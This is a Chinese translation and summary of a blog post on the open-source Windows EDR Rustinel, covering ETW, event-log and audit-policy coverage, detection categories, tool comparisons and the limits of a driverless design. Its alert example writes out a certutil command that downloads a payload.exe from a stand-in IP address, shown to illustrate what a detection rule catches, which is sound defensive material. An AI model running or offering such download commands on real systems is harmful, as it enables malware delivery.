# Windows 开源 EDR：工具、遥测与检测 — 翻译与总结

> 原文：[Open-Source EDR for Windows: Tools, Telemetry, and Detection](https://rustinel.io/blog/open-source-edr-for-windows/)
> 原文更新：2026 年 10 月
> 翻译与总结：2026-11-13
> 归类：`edr` / 平台遥测

## 一、这篇在说什么

Windows 端点检测从「转发日志的 Agent」到「在端点上评估规则的运行时」都有人叫 EDR。作者的分界和 Linux 篇相同：采集内核级遥测，评估检测逻辑，产出可处置告警。只采集转发的是遥测 Agent。

Rustinel 在 Windows 上从 **ETW** 采集，并订阅 **System 和 Security** 事件日志，本地评估 Sigma、YARA、IOC，输出 ECS NDJSON。Windows 是它三个平台里覆盖最宽的一个。没有专有格式，也不要求云后端。

## 二、ETW、Sysmon、事件日志

### ETW

ETW 是 Windows 原生内核跟踪设施，也是这上面最低、最灵活的遥测来源。消费者可以订阅进程创建、网络、文件、注册表、PowerShell、WMI、镜像加载、DNS 等提供程序。Sysmon 的遥测最终也大多来自 ETW。直接建在 ETW 上，能碰到 Sysmon 不暴露的提供程序和事件类型。代价是原始 ETW 要先解析和归一化才适合检测。

### Sysmon

Sysmon 安装内核驱动，过滤并格式化事件，用众所周知的事件 ID 写进 Windows 事件日志。它站在 ETW 和其他内核机制之上，给出一份为检测整理过的流。社区和 Sigma 规则库很大。主要限制是检测发生在转发之后的 SIEM，不是端点上。

### 事件日志

事件日志是 Sysmon、Windows Security（4688、4624 等）和应用日志的输出通道，也是 SIEM Agent 通常转发的东西。转发适合合规和关联，但事件发生和检测之间多了一段延迟。

对认真的 Windows 传感器，事件日志不是可选项。**ETW 不携带 Security 通道**，登录、对象访问、目录服务变更只能靠事件日志订阅。Rustinel 两边都读，并用 `event.provider` 记成 `etw` 或 `windows_event_log`。

容易踩的坑：**Security 通道覆盖取决于主机审计策略。** 默认只审计登录（4624）。其余要打开审计子类；对象访问还要 SACL。订阅照样成功，规则照样对着一个看起来活跃的采集器加载，事件却永远不来。要查的是主机策略，不是 Agent 健康检查。

```mermaid
flowchart TD
  ETW["ETW 提供程序<br/>进程 网络 文件 注册表<br/>PowerShell WMI DNS 镜像加载"] --> AGENT["用户态解析"]
  EVL["事件日志订阅<br/>System + Security"] --> AGENT
  POL["主机审计策略 / SACL<br/>传感器不修改、也看不见它是关的"] -.-> EVL
  AGENT --> NORM["同一套跨平台 ECS 模型"]
  NORM --> DET["Sigma / YARA / IOC"]
  DET --> ALERT["ECS NDJSON"]
```

## 三、Windows 检测要覆盖的类别

| 类别 | 要点 |
|------|------|
| 进程 | 命令行、父进程、映像路径、用户 |
| 网络 | 出入站 TCP/UDP，带进程归因 |
| 文件 | 尤其 `%TEMP%`、`%APPDATA%`、系统目录 |
| 注册表 | Run 键、服务配置、安全策略、持久化 |
| PowerShell | 4104 脚本块；4103 模块日志。只有 Windows PowerShell 5.1 走这个提供程序，PowerShell 7（`pwsh`）用另一个，不在覆盖里 |
| WMI | 消费者和订阅，持久化与横向移动 |
| 镜像加载 | DLL 和驱动，注入与恶意模块 |
| 计划任务 | Task Scheduler 上的新建 |
| 服务 | 安装和服务二进制路径变更 |
| DNS | Microsoft-Windows-DNS-Client |

4104 对可疑脚本块，策略关掉也能到传感器。**4103 在 Module Logging 打开之前根本不存在。** 4103 的文本用主机显示语言写，匹配英文标签的规则在本地化主机上不响。这点在静默失效篇里展开。

## 四、开源工具对照

| 工具 | 遥测 | 检测 | 告警格式 |
|------|------|------|----------|
| Rustinel | Windows ETW，Linux eBPF | Sigma + YARA + IOC，端点本地 | ECS NDJSON |
| Sysmon | ETW / 内核驱动 | 配置过滤；检测在 SIEM | Windows 事件日志 |
| Wazuh | 事件日志、Sysmon、FIM | 规则在 manager | Wazuh alerts JSON |
| osquery | 进程、套接字、注册表的 SQL 状态 | 定时查询 + FIM；无本地实时引擎 | JSON 日志 |
| Velociraptor | ETW、WMI、事件日志 | VQL 狩猎和监控，偏取证 / 狩猎 | JSON |
| NXLog CE | 事件日志转发 | 日志投递；检测在 SIEM | 可配置（syslog、JSON） |

分界仍是检测发生在哪。Sysmon、Wazuh Agent、osquery 主要采集转发。Rustinel 在端点评估 Sigma，告警可以在转发完成前产生，规则在可版本化的文件里。

## 五、ETW 路线故意放弃的东西

不装内核驱动是刻意的取舍。够不到或来晚的东西：

| 限制 | 测量或后果 |
|------|------------|
| 进程哈希算得晚，镜像加载没有哈希 | ETW 不提供 `Hashes` 或 `Imphash`。Rustinel 在事件之后对文件做哈希，选这些字段的规则走延迟通道，最多晚 2 秒，对着当时的文件。回放里不能匹配。镜像加载事件不带哈希 |
| 没有注入遥测 | 没有 CreateRemoteThread、ProcessAccess、命名管道、驱动加载的等价物。注入类 TTP 几乎无痕迹。语料里对应 `process_access`、`pipe_created`、`create_remote_thread` 共 64 条规则 |
| 若干建模字段永远为空 | 进程事件的 `CurrentDirectory`；镜像加载和计划任务上的 `User`；镜像加载上的 `Signed`；计划任务上的 `TaskContent`。引用它们的规则能加载，永不匹配 |
| 命令行是回填的 | 没有 Kernel-Process 事件携带 `CommandLine`。传感器查询仍活着的进程，和进程退出赛跑。2000 进程基准上测到 99.9%，不是 100% |
| 启动前已经打开的句柄上的写入看不见 | 内核文件提供程序用指针标识目标，路径从「说出名字的那次 open」学来。一次测量的 45 秒窗口里，33029 个文件事件只解析了 399 个。窗口随句柄回收收窄 |

2026 年 8 月那次运行：**2875 条 SigmaHQ Windows 规则里 2138 条（74.4%）能开火**。448 条卡在缺失的采集器，289 条卡在不可用字段。之后若干阻碍被修掉，作者让把 74.4% 当成下限。

## 六、LOLBin 告警示例

`cmd.exe` 拉起：

```text
certutil.exe -urlcache -split -f http://203.0.113.42/payload.exe C:\Users\Public\payload.exe
```

告警是扁平 ECS：`event.provider: etw`，`event.code: 1`，`rule.engine: Sigma`，父进程 `cmd.exe` 保留在告警里。规则库把 certutil 下载放在 **Low / Hunting**，并写明在合法使用 certutil 的环境里会吵。示例里的级别是 High，和规则库的分级不一定是同一条规则。

## 七、部署时要核对的

- 目标是 Windows 10/11 和 Server 2016+。更老版本的 ETW 提供程序行为会有差别。
- 订阅 ETW 要管理权限。以 Windows 服务、专用服务账户运行。
- 和商业 EDR 共存时，Rustinel 不装内核驱动，多数情况下没有驱动冲突。仍要在目标环境验证，这篇没有给出共存测试。
- 忙服务器上的进程和网络事件量很大。规则集从有目标的集合往上加。
- PowerShell：组策略里同时开脚本块日志和模块日志。4103 不开就没有事件，文本还是显示语言。
- 审计策略：Security 通道规则在对应子类打开之前是惰性的；对象访问还要 SACL。不要先下结论说规则坏了。

## 八、相对商业 Windows EDR 的取舍

作者列出来的，是这个运行时的形状，不是未完成清单：

- 没有隔离、远程 shell、隔离文件或回滚。可选响应只是默认关闭的进程终止。
- 没有舰队控制台或策略下发 UI。
- 没有企业级防篡改。高权限攻击者可以停 ETW 跟踪或杀掉 Agent。
- 没有内核驱动，看不见内核态 rootkit，也看不见对遥测的直接篡改。
- 检测质量在你的 Sigma/YARA 文件里，维护也在你这边。

## 九、一句话

Windows 侧是 ETW 加 System/Security 订阅，不装驱动。覆盖比 Linux 和 macOS 宽，但 Security 通道会被默认审计策略静默掏空，注入类事件结构性缺失，哈希是事后补的，启动后一段时间文件路径几乎对不上。
